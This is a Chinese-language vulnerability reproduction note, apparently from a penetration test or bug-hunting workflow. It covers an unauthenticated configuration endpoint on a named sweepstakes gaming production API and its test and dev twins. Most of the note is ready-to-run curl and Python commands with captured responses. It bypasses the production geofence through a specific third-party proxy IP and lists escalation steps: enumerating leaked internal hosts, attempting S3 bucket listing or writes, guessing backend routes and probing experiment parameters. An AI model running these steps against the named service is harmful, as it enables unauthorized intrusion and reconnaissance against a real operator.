# Sweeps 运营后台 API GET /gamesConfiguration 未授权读取全量游戏配置

> 同一缺陷已在三个独立环境复现：
> - 生产 `api.<brand>.com`（本条目主验证，finding 646）：75 条 / 40062B，
>   内部游戏宿主集中在 `<game>.production.rubygames.tech`
> - `api.test.sweeps.<domain>`（finding 632）：79 条 / 41229B
> - `api.dev.sweeps.<domain>`（finding 633）：75 条
> 判据、请求、失败原因完全一致，换 host 即可。定性为「单条 GET 路由被置于认证中间件之前」。

## 前提
- 无需账号、Cookie 或 Token（完全匿名）。
- **生产域按源 IP 做地区围栏**：非美国出口直连 `api.rubysweeps.com` 返回 `403 / 738B`；
  经美国出口代理（实测 `http://3.12.102.40:3128`）返回 200。复现时先确认出口。
- 生产环境无 `sweeps.<domain>` 中间段，直接就是 `api.<brand>.com`；非生产为 `api.<env>.sweeps.<domain>`。
- 本机若设了系统代理，务必显式 `-x` 指定出口或 `--noproxy '*'`，否则回包被污染导致误判。

## 一、主判据
```bash
# 生产
curl -sk -x http://<US_PROXY>:3128 -D headers.txt -o gc.json \
  -w '\nHTTP %{http_code} %{size_download}B\n' \
  'https://api.<brand>.com/gamesConfiguration'

# test / dev
curl -sk --noproxy '*' -D headers.txt -o gc.json \
  -w '\nHTTP %{http_code} %{size_download}B\n' \
  'https://api.<env>.sweeps.<domain>/gamesConfiguration'

head -20 headers.txt
python3 - <<'PY'
import json
d = json.load(open('gc.json'))
print('count =', len(d))
print('keys  =', list(d[0].keys()))
print('sample=', {k: d[0][k] for k in ('gameId','gameCode','gameName','developerContract')})
PY
```

实测回显 A（生产 api.rubysweeps.com，2026-11-10，经美国代理，无任何认证头）：
```
HTTP/1.1 200 OK
Content-Type: application/json
→ 40062 字节，JSON 数组 len = 75
[{"gameId":"01a046b6-8506-75a5-8048-59dca95e5b02","gameCode":"pork-heist","gameName":"Pork Heist",
  "createdAt":"2026-08-28T04:52:41.862Z","lastModifiedAt":"2026-08-28T04:52:41.862Z",
  "metadata":{"event":"pork_heist","search":["pig","pork","hold","spin","thief","robber","bank","vault","heist"],
              "vendor":"rpn","gameUrl":"https://pork-heist.production.rubygames.tech",
              "imageUrl":"https://<public-assets-bucket>.s3.us-east-1.amazonaws.com/gametiles/portrait_pork-heist.webp",
              "orientation":"landscape"},
  "deletedAt":null,"developerContract":"lw-new"}]
```
同批 75 条中 `metadata.gameUrl` 去重后得到 74 个内部宿主：绝大多数为
`https://<game>.production.rubygames.tech`，另有少量 `https://<game>.rubysweeps.com`
以及 `https://project-arrow.test.rubygames.tech`（test 宿主）、带 `?cohort=groupA/groupB`
与 `?subgame=area-69` 的实验/营销入口。

实测回显 B（test，41229B / 79 条；dev，75 条）：
```
HTTP/2 200
content-type: application/json; charset=utf-8
content-length: 41229
x-powered-by: Express
access-control-allow-credentials: true
etag: W/"a10d-..."
```
📌 条数与 content-length 随环境与运营数据变动，不要把字节数写死成判据，
用「200 + application/json + JSON 数组 + 元素含 gameCode/metadata」判断。

## 二、证明「不是缓存、不是白名单 token」
```bash
curl -sk --noproxy '*' -H 'Authorization: Bearer eyJhbGciOiJub25lIn0.e30.' \
  -o /dev/null -w 'HTTP %{http_code} %{size_download}B\n' \
  'https://api.<env>.sweeps.<domain>/gamesConfiguration'
```
test 环境实测仍是 `200 / 同字节数 / 同内容` → 服务端不解析该请求的认证信息，
排除"某个有效 token 命中缓存"的解释。

## 三、阴性对照（定性关键，必须做）
```bash
# ① 同后端其它运营读路由：应 401
for p in /users /permissions /roles /payments /bets /userCount /userTiers /purchasePacks \
         /jackpots/config /accountsAdjustmentTypes /dailyWheelConfigs /userRewardData \
         /attributionCodeList /paytables/paytableNames /promos /cashOuts /roleAssignments; do
  printf '%-26s ' "$p"
  curl -sk -x http://<US_PROXY>:3128 -o /dev/null -w 'HTTP %{http_code} %{size_download}B\n' \
    "https://api.<brand>.com$p"
done

# ② 未知路径 + 健康检查，用来区分网关兜底
curl -sk -x http://<US_PROXY>:3128 -o - -w '\n%{http_code}\n' https://api.<brand>.com/health
curl -sk -x http://<US_PROXY>:3128 -o - -w '\n%{http_code}\n' https://api.<brand>.com/nosuchpath123

# ③ 写方法：应 401（或带合法 ID token 时 400 user not found）
curl -sk -X POST -H 'Content-Type: application/json' -d '{}' \
  -w '\nHTTP %{http_code}\n' 'https://api.<brand>.com/gamesConfiguration'
```

实测（生产）：
```
/users           HTTP 401 34B
/permissions     HTTP 401 34B
/roles           HTTP 401 34B
/payments        HTTP 401 34B
/bets            HTTP 401 34B
/health          HTTP 200 2B
/nosuchpath123   HTTP 404 17B   → "Method not found."
```
非生产（test/dev）：16+ 条读路由全部 `401 / 34B {"message":"invalid access token"}`；
`POST /gamesConfiguration` 无 token → 401；带合法 Firebase token 但后端无该用户记录 →
`400 {"message":"user not found"}`（说明正常链路会校验身份与后端 staff 记录，GET 是漏挂）。

结论口径：**只有 `/gamesConfiguration` 这一条 GET 路由被置于认证之前**，不是整站无鉴权。
若对照组也返回 200，则属整站无鉴权，不能套用本条的"挂载顺序错误"结论。

## 四、把泄露面转成下一步资产
```bash
python3 - <<'PY'
import json
d = json.load(open('gc.json'))
urls, buckets, contracts, codes = set(), set(), set(), set()
for g in d:
    m = g.get('metadata') or {}
    for k in ('gameUrl', 'imageUrl'):
        if m.get(k): urls.add(m[k])
    if m.get('imageUrl'): buckets.add(m['imageUrl'].split('/')[0])
    contracts.add(g.get('developerContract'))
    codes.add(g.get('gameCode'))
print('games     =', len(codes))
print('contracts =', sorted(x for x in contracts if x))
for u in sorted(urls): print(u)
PY
```
产出：内部游戏前端宿主清单（`<game>.production.rubygames.tech`、`<game>.rubysweeps.com`、
少量 `*.test.rubygames.tech`）、公共素材桶名（S3，`gametiles/` 前缀）、`event/vendor/cohort`
实验标识、`developerContract`（承包商/合约标签）。
后续优先顺序：① 对导出的内部游戏宿主做指纹与未授权面枚举；② 试公共素材桶列举/写入
（用对象存储未授权判据，注意 SPA 回落假阳性）；③ 拿 `developerContract` 与 gameCode
去猜同族后端路由；④ 用 `?cohort=` / `?subgame=` 参数做业务侧逻辑探测。

## 五、失败时的常见原因
- **生产直连 403**：地区围栏，换美国出口代理（本次实测 `http://3.12.102.40:3128` 可用）。
- 走错代理/系统代理：回包落到 CDN 或他处，出现 403/空白/其他环境数据 → 显式 `-x` 或 `--noproxy '*'`。
- 用错环境：生产是 `api.<brand>.com`，非生产是 `api.<env>.sweeps.<domain>`；404 不等于证否。
- 路径带尾斜杠或前缀：`/gamesConfiguration/` → 可能 404；按前端请求原文精确匹配。
- 只看 200 不看 body：SPA 兜底或网关也会 200 返回 HTML，必须校验 `content-type` 与 JSON 结构。
- 声称"整站无鉴权"：没做第三节阴性对照的结论不可信。
